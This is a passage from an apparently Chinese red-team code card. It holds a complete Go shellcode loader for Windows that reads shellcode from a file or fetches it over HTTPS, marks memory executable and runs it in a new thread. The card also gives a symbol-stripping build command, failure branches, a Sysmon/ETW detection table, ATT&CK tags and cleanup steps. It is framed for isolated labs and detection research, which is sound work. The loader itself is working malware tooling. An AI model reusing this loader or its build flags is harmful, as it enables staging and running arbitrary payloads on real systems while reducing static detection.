	fs.StringVar(&cliLevel, "log-level", "", "<LOG_LEVEL>")
	fs.StringVar(&cliLogFile, "log-file", "", "<LOG_FILE>")
	fs.StringVar(&cliFile, "shellcode-file", "", "<SHELLCODE_FILE> path")
	fs.StringVar(&cliURL, "shellcode-url", "", "<SHELLCODE_URL> (https lab endpoint)")
	fs.StringVar(&cliSource, "source", "", "input source: file or http")
	fs.StringVar(&cliMode, "mode", "", "memory mode: rw-rx or rwx")
	fs.BoolVar(&selftest, "selftest", false, "read-only input validation; no execution")
	fs.BoolVar(&help, "help", false, "print usage")
	if err := fs.Parse(args); err != nil { return nil, 1, "E_ARG: " + oneLine(err.Error(), 200) }
	if fs.NArg() != 0 { return nil, 1, "E_ARG: unexpected positional argument" }
	if help { c.help = true; return c, 0, "" }
	res := loadConfigFile(cliConfig)
	if res.rc != 0 { return nil, res.rc, res.errText }
	c.configPath, c.unknownFields = res.path, res.unknown
	c.logLevel = pick(cliLevel, "CSKF_LOG_LEVEL", "log_level", defaultLogLevel, res.fields)
	c.logFile = pick(cliLogFile, "CSKF_LOG_FILE", "log_file", defaultLogFile, res.fields)
	c.shellcodeFile = pick(cliFile, "CSKF_SHELLCODE_FILE", "shellcode_file", defaultShellcodeFile, res.fields)
	c.shellcodeURL = pick(cliURL, "CSKF_SHELLCODE_URL", "shellcode_url", defaultShellcodeURL, res.fields)
	c.source = pick(cliSource, "CSKF_SOURCE", "source", defaultSource, res.fields)
	c.mode = pick(cliMode, "CSKF_MODE", "mode", defaultMode, res.fields)
	c.selftest = selftest
	if err := validateConfig(c); err != nil { return nil, 1, err.Error() }
	return c, 0, ""
}

type ioResult struct { data []byte; rc int; errText, remoteAddr string }

// readShellcodeFile 一次 ReadFile 后校验长度；空文件按 E_ARG(1)，>16 MiB 按 E_ARG(1)。
func readShellcodeFile(path string) ioResult {
	info, err := os.Stat(path)
	if err != nil {
		if os.IsNotExist(err) { return ioResult{rc: 1, errText: "E_NOT_FOUND: shellcode file does not exist"} }
		if os.IsPermission(err) { return ioResult{rc: 4, errText: "E_PERM: shellcode file access denied"} }
		return ioResult{rc: 2, errText: "E_INTERNAL: stat shellcode file failed"}
	}
	if info.IsDir() { return ioResult{rc: 1, errText: "E_ARG: shellcode path is a directory"} }
	data, err := os.ReadFile(path)
	if err != nil {
		if os.IsPermission(err) { return ioResult{rc: 4, errText: "E_PERM: shellcode file read denied"} }
		if os.IsNotExist(err) { return ioResult{rc: 1, errText: "E_NOT_FOUND: shellcode file does not exist"} }
		return ioResult{rc: 2, errText: "E_INTERNAL: read shellcode file failed"}
	}
	if len(data) == 0 { return ioResult{rc: 1, errText: "E_ARG: empty shellcode file"} }
	if len(data) > maxShellcodeBytes { return ioResult{rc: 1, errText: "E_ARG: shellcode file exceeds 16 MiB"} }
	return ioResult{data: data}
}

// fetchShellcode 从本机/隔离测试端点读取测试桩：强制 TLS、禁重定向、双层 16 MiB 上限。
func fetchShellcode(rawURL string) ioResult {
	u, err := validateLabURL(rawURL)
	if err != nil { return ioResult{rc: 1, errText: err.Error()} }
	client := &http.Client{
		Timeout: 10 * time.Second,
		Transport: &http.Transport{
			// 保持系统根证书校验（InsecureSkipVerify 默认 false），不提供关闭开关。
			TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12},
			Proxy: nil, // 不使用环境代理，避免靶场流量外泄
			DialContext: (&net.Dialer{Timeout: 5 * time.Second}).DialContext,
		},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }, // 禁 3xx 外跳
	}
	req, err := http.NewRequest(http.MethodGet, u.String(), nil)
	if err != nil { return ioResult{rc: 1, errText: "E_ARG: invalid HTTP request"} }
	resp, err := client.Do(req)
	remote := u.Host // 已拒绝 userinfo，因此只含主机与端口
	if err != nil {
		var verifyErr *tls.CertificateVerificationError
		var hostErr x509.HostnameError
		var authErr x509.UnknownAuthorityError
		var netErr net.Error
		if errors.As(err, &verifyErr) || errors.As(err, &hostErr) || errors.As(err, &authErr) {
			return ioResult{rc: 3, errText: "E_VERIFY: TLS certificate verification failed", remoteAddr: remote}
		}
		if errors.As(err, &netErr) && netErr.Timeout() {
			return ioResult{rc: 2, errText: "E_TIMEOUT: HTTPS request timed out", remoteAddr: remote}
		}
		return ioResult{rc: 2, errText: "E_NET: " + oneLine(err.Error(), 200), remoteAddr: remote}
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return ioResult{rc: 3, errText: fmt.Sprintf("E_VERIFY: HTTP status %d", resp.StatusCode), remoteAddr: remote}
	}
	if resp.ContentLength > maxShellcodeBytes {
		return ioResult{rc: 1, errText: "E_ARG: declared Content-Length exceeds 16 MiB", remoteAddr: remote}
	}
	// LimitReader 多读 1 字节，覆盖 Content-Length 缺失或与实际长度不符的情况。
	data, err := io.ReadAll(io.LimitReader(resp.Body, maxShellcodeBytes+1))
	if err != nil {
		var netErr net.Error
		if errors.As(err, &netErr) && netErr.Timeout() {
			return ioResult{rc: 2, errText: "E_TIMEOUT: HTTPS body read timed out", remoteAddr: remote}
		}
		return ioResult{rc: 2, errText: "E_NET: HTTPS body read failed", remoteAddr: remote}
	}
	if len(data) == 0 { return ioResult{rc: 1, errText: "E_ARG: empty HTTP body", remoteAddr: remote} }
	if len(data) > maxShellcodeBytes { return ioResult{rc: 1, errText: "E_ARG: HTTP body exceeds 16 MiB", remoteAddr: remote} }
	return ioResult{data: data, remoteAddr: remote}
}

// win32API 保存 kernel32.dll 的延迟解析导出；CreateThread 按清单行走 syscall.Syscall6(Addr(), 6, ...)。
type win32API struct {
	virtualAlloc, virtualProtect, flushInstructionCache, createThread *syscall.LazyProc
	waitForSingleObject, getExitCodeThread, virtualFree, closeHandle *syscall.LazyProc
}

// loadWin32API 只在执行路径调用；--selftest 不进入此处，不触发 LoadLibraryExW/GetProcAddress。
func loadWin32API() (*win32API, error) {
	dll := syscall.NewLazyDLL("kernel32.dll")
	api := &win32API{
		virtualAlloc: dll.NewProc("VirtualAlloc"),
		virtualProtect: dll.NewProc("VirtualProtect"),
		flushInstructionCache: dll.NewProc("FlushInstructionCache"),
		createThread: dll.NewProc("CreateThread"),
		waitForSingleObject: dll.NewProc("WaitForSingleObject"),
		getExitCodeThread: dll.NewProc("GetExitCodeThread"),
		virtualFree: dll.NewProc("VirtualFree"),
		closeHandle: dll.NewProc("CloseHandle"),
	}
	for _, p := range []*syscall.LazyProc{
		api.virtualAlloc, api.virtualProtect, api.flushInstructionCache, api.createThread,
		api.waitForSingleObject, api.getExitCodeThread, api.virtualFree, api.closeHandle,
	} {
		if err := p.Find(); err != nil { return nil, err }
	}
	return api, nil
}

// 以下包装统一「r1 == 0 判失败 → 立刻 GetLastError」语义：
// LazyProc.Call 的 lastErr 在 Windows 上可能带陈旧 LastError，不能单独作为失败判据。
func (a *win32API) alloc(size, protect uintptr) (uintptr, syscall.Errno) {
	r1, _, _ := a.virtualAlloc.Call(0, size, memCommit|memReserve, protect)
	if r1 == 0 { return 0, syscall.GetLastError() }
	return r1, 0
}
func (a *win32API) protect(addr, size, newProtect uintptr) (uintptr, syscall.Errno) {
	var oldProtect uintptr // lpflOldProtect 必须指向可写 DWORD，不能为 NULL
	r1, _, _ := a.virtualProtect.Call(addr, size, newProtect, uintptr(unsafe.Pointer(&oldProtect)))
	if r1 == 0 { return 0, syscall.GetLastError() }
	return oldProtect, 0
}
func (a *win32API) flush(addr, size uintptr) syscall.Errno {
	r1, _, _ := a.flushInstructionCache.Call(currentProcess, addr, size) // hProcess 为伪句柄，无需关闭
	if r1 == 0 { return syscall.GetLastError() }
	return 0
}
func (a *win32API) createThread(startAddr uintptr) (uintptr, syscall.Errno) {
	// 清单行要求 syscall.Syscall 调用 CreateThread；x64 下共 6 个参数，
	// 故用同系列 syscall.Syscall6（syscall.Syscall 只接受 3 个参数）。
	// 参数：lpThreadAttributes=NULL（默认安全属性、不可继承）、dwStackSize=0（默认栈）、
	// lpStartAddress=可执行页地址、lpParameter=NULL、dwCreationFlags=0（立即运行）、
	// lpThreadId=NULL（不需要线程 ID）。r1 为 HANDLE，失败为 0；err 可能含陈旧 LastError。
	handle, _, _ := syscall.Syscall6(a.createThread.Addr(), 6, 0, 0, startAddr, 0, 0, 0)
	if handle == 0 { return 0, syscall.GetLastError() }
	return handle, 0
}
func (a *win32API) wait(handle uintptr) (uint32, syscall.Errno) {
	r1, _, _ := a.waitForSingleObject.Call(handle, infinite)
	if uint32(r1) == waitFailed { return uint32(r1), syscall.GetLastError() }
	return uint32(r1), 0
}
func (a *win32API) exitCode(handle uintptr) (uint32, syscall.Errno) {
	var code uint32 // LPDWORD 输出线程 32 位退出码
	r1, _, _ := a.getExitCodeThread.Call(handle, uintptr(unsafe.Pointer(&code)))
	if r1 == 0 { return 0, syscall.GetLastError() }
	return code, 0
}
func (a *win32API) free(addr uintptr) syscall.Errno {
	r1, _, _ := a.virtualFree.Call(addr, 0, memRelease) // MEM_RELEASE 要求 dwSize=0
	if r1 == 0 { return syscall.GetLastError() }
	return 0
}
func (a *win32API) close(handle uintptr) syscall.Errno {
	r1, _, _ := a.closeHandle.Call(handle)
	if r1 == 0 { return syscall.GetLastError() }
	return 0
}

// win32ExitCode 把 Win32 错误码映射到 D02 第 5.1 节退出码与短码。
func win32ExitCode(e syscall.Errno) (int, string) {
	switch uint32(e) {
	case 5, 6: return 4, "E_PERM" // ERROR_ACCESS_DENIED, ERROR_INVALID_HANDLE
	case 87: return 1, "E_ARG"    // ERROR_INVALID_PARAMETER
	default: return 2, "E_INTERNAL" // 如 ERROR_NOT_ENOUGH_MEMORY(8)、ERROR_COMMITMENT_LIMIT(1455)
	}
}

// zeroBytes 清零输入副本，避免测试桩字节长期滞留在 Go 堆上。
func zeroBytes(b []byte) { for i := range b { b[i] = 0 }; runtime.KeepAlive(b) }

// zeroUintptrMem 清零 VirtualAlloc 页；地址来自系统调用而非 Go 堆，在 VirtualFree 前有效且不被 GC 移动。
func zeroUintptrMem(addr, size uintptr) {
	if addr == 0 || size == 0 { return }
	region := unsafe.Slice((*byte)(unsafe.Pointer(addr)), size)
	for i := range region { region[i] = 0 }
	runtime.KeepAlive(region)
}

// runSelftest 只读：校验配置、输入可达性与长度/摘要，不执行载荷、不调用 Win32 API。
func runSelftest(c *config, lg *logger) int {
	start := time.Now()
	res := readShellcodeFile(c.shellcodeFile)
	if c.source == "http" { res = fetchShellcode(c.shellcodeURL) }
	if res.rc != 0 { lg.fail("selftest.input", res.rc, "read-only input validation failed", res.errText, res.remoteAddr); return res.rc }
	sum := sha256.Sum256(res.data)
	lg.emit("INFO", "selftest.input", 0, "read-only input validation passed; no memory allocation or thread created",
		"", res.remoteAddr, intPtr(len(res.data)), durPtr(time.Since(start)))
	lg.info("selftest.digest", "sha256[0:8]="+hex.EncodeToString(sum[:4]), nil, nil) // D02 第 4.3 节：只记前 8 位
	zeroBytes(res.data)
	return 0
}

// execute 执行 Win32 调用链；defer 按「关句柄 → 恢复 RW 并清零页 → VirtualFree → 清零输入」清理。
func execute(c *config, api *win32API, payload []byte, lg *logger) int {
	start, allocSize := time.Now(), uintptr(len(payload))
	var base, threadHandle uintptr
	win32Fail := func(event, op string, e syscall.Errno) int {
		rc, code := win32ExitCode(e)
		lg.fail(event, rc, op+" failed", fmt.Sprintf("%s: Win32=%d", code, uint32(e)), "")
		return rc
	}
	defer func() {
		if threadHandle != 0 {
			if e := api.close(threadHandle); e != 0 { lg.warn("handle.close", "CloseHandle failed", fmt.Sprintf("Win32=%d", uint32(e))) }
		}
		if base != 0 {
			if c.mode == "rw-rx" { _, _ = api.protect(base, allocSize, pageReadWrite) } // RX 页不可写，先改回 RW
			zeroUintptrMem(base, allocSize)
			if e := api.free(base); e != 0 { lg.warn("mem.free", "VirtualFree failed", fmt.Sprintf("Win32=%d", uint32(e))) }
		}
		zeroBytes(payload)
		lg.info("mem.cleanup", "thread handle closed, executable page zeroed and released", nil, durPtr(time.Since(start)))
	}()

	// 1. 分配私有页：rw-rx 先 RW，rwx 直接 RWX。
	initialProtect, allocEvent := uintptr(pageReadWrite), "mem.alloc.rw"
	if c.mode == "rwx" { initialProtect, allocEvent = pageExecuteReadWrite, "mem.alloc.rwx" }
	var errno syscall.Errno
	base, errno = api.alloc(allocSize, initialProtect)
	if base == 0 { return win32Fail("mem.alloc", "VirtualAlloc", errno) }
	lg.emit("INFO", allocEvent, 0, "private memory committed", "", "", intPtr(len(payload)), nil)

	// 2. 复制测试桩到目标页，随后清零 Go 堆中的输入副本。
	copy(unsafe.Slice((*byte)(unsafe.Pointer(base)), allocSize), payload)
	zeroBytes(payload)

	if c.mode == "rwx" {
		if errno = api.flush(base, allocSize); errno != 0 { return win32Fail("mem.flush", "FlushInstructionCache", errno) }
		lg.emit("INFO", "mem.copy", 0, "shellcode copied into RWX private page", "", "", intPtr(len(payload)), nil)
	} else {
		// RW→RX：VirtualProtect 以页粒度把 PAGE_READWRITE 翻转为 PAGE_EXECUTE_READ。
		if _, errno = api.protect(base, allocSize, pageExecuteRead); errno != 0 {
			return win32Fail("mem.protect", "VirtualProtect(PAGE_EXECUTE_READ)", errno)
		}
		if errno = api.flush(base, allocSize); errno != 0 { return win32Fail("mem.flush", "FlushInstructionCache", errno) }
		lg.emit("INFO", "mem.protect.rx", 0, "page protection changed RW -> RX", "", "", intPtr(len(payload)), nil)
	}

	// 3. 创建本进程内线程；syscall.Syscall6 阻塞期间 Go 运行时锁定当前 OS 线程。
	threadHandle, errno = api.createThread(base)
	if threadHandle == 0 { return win32Fail("thread.create", "CreateThread", errno) }
	lg.info("thread.create", "local thread created at committed page", nil, nil)

	// 4. 等待载荷线程退出；必须在此返回后才清零并释放内存，否则产生 use-after-free。
	status, errno := api.wait(threadHandle)
	if status == waitFailed { return win32Fail("thread.wait", "WaitForSingleObject", errno) }
	if status != waitObject0 { // INFINITE 下正常不会触发；保留分支便于后续调整等待策略
		lg.fail("thread.wait", 2, "unexpected wait status", fmt.Sprintf("E_TIMEOUT: status=0x%x", status), "")
		return 2
	}
	msg := "shellcode thread exited (WAIT_OBJECT_0)"
	if exitCode, e := api.exitCode(threadHandle); e == 0 {
		msg = fmt.Sprintf("shellcode thread exited (WAIT_OBJECT_0, thread exit code=%d)", exitCode)
	}
	lg.emit("INFO", "thread.wait", 0, msg, "", "", nil, durPtr(time.Since(start)))
	return 0
}

func printUsage() {
	_, _ = fmt.Fprint(os.Stderr, "R-C2X-42 Go Shellcode loader (isolated lab only)\n"+
		"  --config <path> --log-level <DEBUG|INFO|WARN|ERROR> --log-file <path>\n"+
		"  --source <file|http> --mode <rw-rx|rwx> --shellcode-file <path>\n"+
		"  --shellcode-url <https-lab-url> --selftest --help\n")
}

func run(args []string) int {
	c, rc, errText := parseConfig(args)
	if c == nil { (&logger{}).fail("config.parse", rc, "configuration rejected", errText, ""); return rc }
	lg, err := newLogger(c.logLevel, c.logFile)
	if err != nil {
		(&logger{}).fail("log.open", 4, "cannot open log file", "E_PERM: "+oneLine(err.Error(), 200), "")
		return 4
	}
	defer lg.close()
	if c.help { printUsage(); return 0 }
	lg.info("config.merged", "configuration merged: cli > env > json > default", nil, nil)
	if c.unknownFields > 0 {
		lg.warn("config.unknown_fields", fmt.Sprintf("config JSON contains %d unknown field(s); ignored", c.unknownFields), "")
	}
	if c.selftest { return runSelftest(c, lg) }

	start := time.Now()
	res := readShellcodeFile(c.shellcodeFile)
	if c.source == "http" { res = fetchShellcode(c.shellcodeURL) }
	if res.rc != 0 { lg.fail("bytes.read", res.rc, "read shellcode input failed", res.errText, res.remoteAddr); return res.rc }
	sum := sha256.Sum256(res.data)
	lg.emit("INFO", "bytes.read", 0, "shellcode bytes read", "", res.remoteAddr, intPtr(len(res.data)), durPtr(time.Since(start)))
	lg.emit("INFO", "bytes.digest", 0, "sha256[0:8]="+hex.EncodeToString(sum[:4]), "", res.remoteAddr, nil, nil)
	api, err := loadWin32API()
	if err != nil {
		zeroBytes(res.data)
		lg.fail("api.resolve", 1, "kernel32.dll export resolve failed", "E_NOT_FOUND: "+oneLine(err.Error(), 200), "")
		return 1
	}
	return execute(c, api, res.data, lg)
}

func main() { os.Exit(run(os.Args[1:])) }
```
条件：仅在已授权隔离靶场、自有进程内使用；输入为自备无害测试桩字节（如 `31 C0 C3`），`<SHELLCODE_URL>` 仅指向本机/隔离测试端点且须启用 TLS；`--selftest` 只读校验输入与大小，不执行、不分配可执行页。
检测/噪声：Sysmon 1（ProcessCreate，含 `CommandLine`）；本地 `CreateThread` 通常不产生 Sysmon 8，跨进程改造变体才可见 Sysmon 8/10；私有 RW→RX 或 RWX 页与 Go 编译器产物特征（体积、导入表、构建 ID、PDB 路径）；ATT&CK T1620/T1027（T1055/T1106 仅作家族对照）。
构建：`GOOS=windows GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w -buildid=" -o GoShellcode加载器.exe GoShellcode加载器.go`（Go 1.22+；D02 第 8 节基线 1.22+，2026-12-22 官方核对 go1.27.5 / go1.26.12；源码仅用标准库，交叉编译无需 Windows SDK；不提交 `.exe` 与 `.bin`）。

## 预期行为与失败分支

- 默认模式（`--source file --mode rw-rx`）：四层合并成功 → 读到 1 B–16 MiB 测试桩 → `VirtualAlloc(PAGE_READWRITE)` → 复制并清零堆内副本 → `VirtualProtect(PAGE_EXECUTE_READ)` → `FlushInstructionCache` → `syscall.Syscall6` 调用 `CreateThread` → `WaitForSingleObject(INFINITE)` 返回 `WAIT_OBJECT_0` → `GetExitCodeThread` 记录退出码 → `defer` 改回 RW、清零、释放并关句柄，退出 0（`E_OK`）。日志顺序：`config.merged`、`bytes.read`、`bytes.digest`、`mem.alloc.rw`、`mem.protect.rx`、`thread.create`、`thread.wait`、`mem.cleanup`。
- RWX 模式（`--mode rwx`）：分配 `PAGE_EXECUTE_READWRITE`，跳过 `VirtualProtect`，复制后 `FlushInstructionCache`，日志出现 `mem.alloc.rwx`、`mem.copy` 而无 `mem.protect.rx`。页同时可读、写、执行，适用于自解码测试桩；检测面更显著。
- `--selftest`：记录 `config.merged`、`selftest.input`、`selftest.digest`，不出现 `mem.alloc.*`、`thread.create`、`thread.wait`；输入不存在、为空、>16 MiB 或 TLS 校验失败时返回对应退出码，不调用 Win32 API。
- 配置错误（未知参数、缺值、位置参数、枚举非法、路径 >260 字符、`..` 越界、`--source http` 缺 URL 或 URL 非 HTTPS/非回环私网/带 query 或 userinfo、显式 `--config` 不存在）：退出 1（`E_ARG` / `E_NOT_FOUND`），不读取输入、不解析 Win32 导出。
- JSON 错误（语法错误、UTF-8 BOM、非法 UTF-8、重复键、顶层非对象、已知字段非字符串、文件 >1 MiB）：退出 3（`E_JSON` / `E_VERIFY`）；未知字段只累计数量并在 `WARN` 记一次。
- 输入错误（`<SHELLCODE_FILE>` 不存在、空文件、>16 MiB、目录路径）：退出 1（`E_NOT_FOUND` / `E_ARG`）；读权限被拒退出 4（`E_PERM`）。HTTPS 连接被拒/DNS 失败/重置退出 2（`E_NET`），超时退出 2（`E_TIMEOUT`），证书不受信任/主机名不匹配/非 200/重定向退出 3（`E_VERIFY`）。
- Win32 失败：`VirtualAlloc`/`VirtualProtect`/`CreateThread` 返回 0 或 `WaitForSingleObject` 返回 `WAIT_FAILED` 时，立刻取 `GetLastError()`，按 5/6 → 4（`E_PERM`）、87 → 1（`E_ARG`）、其余 → 2（`E_INTERNAL`）映射。常见诱因包括 ACG/HVCI 阻止可执行私有页、地址空间不足、CFG 或 EDR 拦截线程创建、测试桩触发异常终止线程。`GetExitCodeThread` 的线程退出码非 0 只写进 `msg`，不改加载器 `rc`。
- 清理失败：`CloseHandle`/`VirtualFree` 在 `defer` 中失败只记 `WARN`（`handle.close`/`mem.free`），不覆盖已确定的主退出码；写 `<LOG_FILE>` 失败同样只记 `WARN` 到 stderr，主退出码不变。

## 对应检测观测

证据等级：Sysmon 事件号与字段、内存取证插件方向为 **[来源报告]**（见库内 [内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md) 2.2 节、[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1、5 节与 [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)）；Go 二进制静态特征与加载器运行期事件的具体组合为 **[预期推理]**，本卡未实机采集。

| 观测面 | 具体事件与字段 | 覆盖条件与盲区 |
| --- | --- | --- |
| Go 编译器产物静态特征 | PE32+ 体积通常 ≥1.5–2 MiB（`CGO_ENABLED=0` 静态运行时）；`.rdata` 中 `go1.xx` 版本串、`runtime.` 字符串与 `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`WaitForSingleObject`/`VirtualFree` 明文 API 串；导入表以 `kernel32.dll`/`ntdll.dll` 运行时导入为主（`LoadLibraryExW`、`GetProcAddress` 等），与体积相比维度偏少；`go version -m <exe>` 可读构建 ID 与模块信息（`-ldflags "-buildid="` 后应为空或缺失）；纯 Go 构建通常无 CodeView PDB 路径，CGO/外部链接器路径需单独核对 | `-s -w -buildid= -trimpath` 会去掉符号、DWARF、构建 ID 与源码绝对路径，但运行时字符串与体积特征仍在；构建 ID 在 PE 中的具体节/资源形式、准确体积与节区清单随 Go 版本变化，**写卡时回填** |
| Sysmon 1 / Security 4688 | `EventID 1` `ProcessCreate`：`Image`、`CommandLine`（含 `--shellcode-file`/`--source`/`--mode`/`--config`）、`ParentImage`、`User`、`Hashes`、`ProcessGuid`、`RuleName`；Windows 安全日志 4688 在启用命令行审核时提供同名进程创建视角 | 需 Sysmon 1 规则启用且 4688 命令行审核开启；只覆盖进程启动，不反映进程内内存页变化；`CommandLine` 不含载荷内容 |
| Sysmon 8 / 10 的适用边界 | `EventID 8` `CreateRemoteThread` 含 `SourceImage`、`TargetImage`、`StartAddress`、`StartModule`；`EventID 10` `ProcessAccess` 含 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`。**本卡在自身进程内调用 `CreateThread` 与 `VirtualAlloc`/`VirtualProtect`，不打开其他进程句柄，因此预期不产生 Sysmon 8 与 Sysmon 10**；两者主要覆盖把本链改成跨进程注入的变体，或外部采集器/检测工具访问该进程时产生的事件 | 见 [内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md) 2.2 节对「本地 `CreateThread` 不产生远程线程事件、同进程操作不触发 ProcessAccess」的说明；不能以「无 8/10」判定无执行 |
| 可执行页分布、导入表与 VAD | 进程私有提交页 `MEM_PRIVATE` 由 `PAGE_READWRITE` 翻为 `PAGE_EXECUTE_READ`（或初始即 `PAGE_EXECUTE_READWRITE`），大小按页粒度 ≥4 KiB；`VirtualQuery` / Volatility `vadinfo`、`malfind`、`ldrmodules` 可对照非映像支持的可执行 VAD、与 PEB 加载列表/磁盘映像的不一致；Sysmon 7 预期**无**指向测试桩的 `ImageLoad`；PE 导入表项数偏少而 `.rdata` 含延迟解析的 Win32 API 名称属非典型编译器组合 | `malfind` 依赖页内容与反汇编特征，3 字节 `31 C0 C3` 桩可能被阈值或启发规则忽略；合法 JIT（.NET/Java/浏览器）与 Go 插件运行时也会出现私有可执行页，需结合父进程、命令行与页来源排除；Sysmon 25 不保证覆盖普通私有可执行页 |
| 内核 ETW 与线程创建 | `Microsoft-Windows-Kernel-Process` 的线程创建事件可覆盖本进程内新线程（事件号与字段按目标系统清单核对，**写卡时回填**）；`Microsoft-Windows-Threat-Intelligence`（ETW-TI）在具备特权消费者时可观察 `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`/`NtCreateThread` 相关内核事件 | ETW-TI 默认不可见，普通 Sysmon/ETW 会话收不到，见 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 5 节；Kernel-Process 需显式订阅 |
| 网络侧（仅 `--source http`） | Sysmon 3 `NetworkConnect`：`Image`、`DestinationIp`、`DestinationPort`；HTTPS 下可见回环/私网 TLS 连接与 SNI，响应体在 TLS 内不可直接匹配；`<SHELLCODE_URL>` 无 query、无重定向、仅 16 MiB 内小响应 | 仅 HTTP 分支触发；TLS 加密后无法从网络日志恢复测试桩内容；`<SHELLCODE_FILE>` 分支无网络事件 |

ATT&CK 归类：`T1620` Reflective Code Loading（将自备代码读入当前进程内存并作为线程入口执行的主技术）、`T1027` Obfuscated Files or Information（`-s -w -buildid= -trimpath` 去除符号/构建 ID/路径与延迟解析 API 名等静态特征收缩方向；本卡未实现加密或编码载荷）。`T1055` Process Injection、`T1106` Native API 仅作 R-C2X-188–190 同族对照，本卡不跨进程，不把 `T1055` 记为本卡主技术。编号与名称仅作出处标注；本卡专属检测规则映射条目**写卡时回填**，不编造已入库规则。

库内相关材料：[T1620 与 T1106 反射加载与本机 API 执行注释](../../../内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[AtomicRedTeam T1620](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1620/T1620.md)、[AtomicRedTeam T1027](../../AtomicRedTeam/atomics/T1027/T1027.md)、[T1027 混淆与编码载荷测试注释](../../T1027-混淆与编码载荷测试注释.md)、[PE 格式与加载器：检测映射](../../../内存与执行环境/PE格式与加载器/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[虚拟内存与执行权限](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)。

## 清理与回滚

- 进程内清理由 `execute` 的 `defer` 完成：先 `CloseHandle` 关闭线程句柄；`rw-rx` 模式先 `VirtualProtect` 改回 `PAGE_READWRITE`，清零执行页后 `VirtualFree(addr, 0, MEM_RELEASE)`；清零 Go 堆中的测试桩副本并 `runtime.KeepAlive` 保证清零不被优化掉。`--selftest` 与失败分支同样清零输入缓冲，且不创建线程或分配可执行页。
- 进程退出即释放余下资源。本卡不创建注册表项、服务、计划任务、持久化文件或监听端口，无需对应恢复命令；若按 `构建：` 行在仓库外生成 `.exe` 或样例 `.bin`，仅删除该次产物，不提交二进制。复验方法：目录中无 `.exe`/`.bin` 残留、任务管理器或 `Get-Process` 中无加载器残留、临时 HTTPS 测试端点已关闭。
- 若启用 `<LOG_FILE>`，该文件由用户自建：先确认内容不含真实数据再删除并复验文件不存在；Windows 下日志文件的 ACL 继承自父目录，隔离靶场可用 `icacls <LOG_FILE>` 核对仅当前用户可读写，不满足则先限制权限再运行。`<CONFIG_FILE>` 与自备测试桩为实验输入，删除前备份自有原件，不删库内材料。
- 若为本卡实验单独启用了 Sysmon/ETW 采集会话，实验结束后停止会话并恢复原配置；恢复办法按 [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md) 与 [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md) 的基线核验清单执行，最后恢复靶场虚拟机快照。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、Go 依赖版本基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-42 清单行与 R-C2X-188–190 对照行；[免杀与终端规避代码卡 README](../README.md)：`loader/` 用途与 R-C2X-42 行（按限制只写卡文件，未改 README 与交接表）。
- [内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[PE 格式与加载器：检测映射](../../../内存与执行环境/PE格式与加载器/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：Sysmon 1/7/8/10/25 字段、ETW-TI 盲区与私有可执行页观测方向。
- [T1620 与 T1106 反射加载与本机 API 执行注释](../../../内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[AtomicRedTeam T1620](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1620/T1620.md)、[AtomicRedTeam T1027](../../AtomicRedTeam/atomics/T1027/T1027.md)、[T1027 混淆与编码载荷测试注释](../../T1027-混淆与编码载荷测试注释.md)、[虚拟内存与执行权限](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)：ATT&CK 编号与 RW/RWX 页权限对照。

### 出处明细

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可 |
| --- | --- | --- | --- | --- | --- |
| Go 文档：syscall 包、`go build` 与 `-ldflags`、`go version -m` | Go 团队 / Google | <https://pkg.go.dev/syscall>、<https://pkg.go.dev/cmd/go> | Go 1.22+（D02 第 8 节基线；2026-12-22 官方核对 go1.27.5、go1.26.12） | 2026-12-22 | BSD-3-Clause（Go 项目；文档与源码以原站声明为准） |
| Windows API 文档：VirtualAlloc、VirtualProtect、FlushInstructionCache、CreateThread、WaitForSingleObject、GetExitCodeThread、VirtualFree、CloseHandle | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/>、<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/>、<https://learn.microsoft.com/en-us/windows/win32/api/handleapi/> | Windows 10/11 x64 对应文档（按目标系统版本核对） | 2026-12-22 | Microsoft 文档 CC BY 4.0（以原站声明为准） |
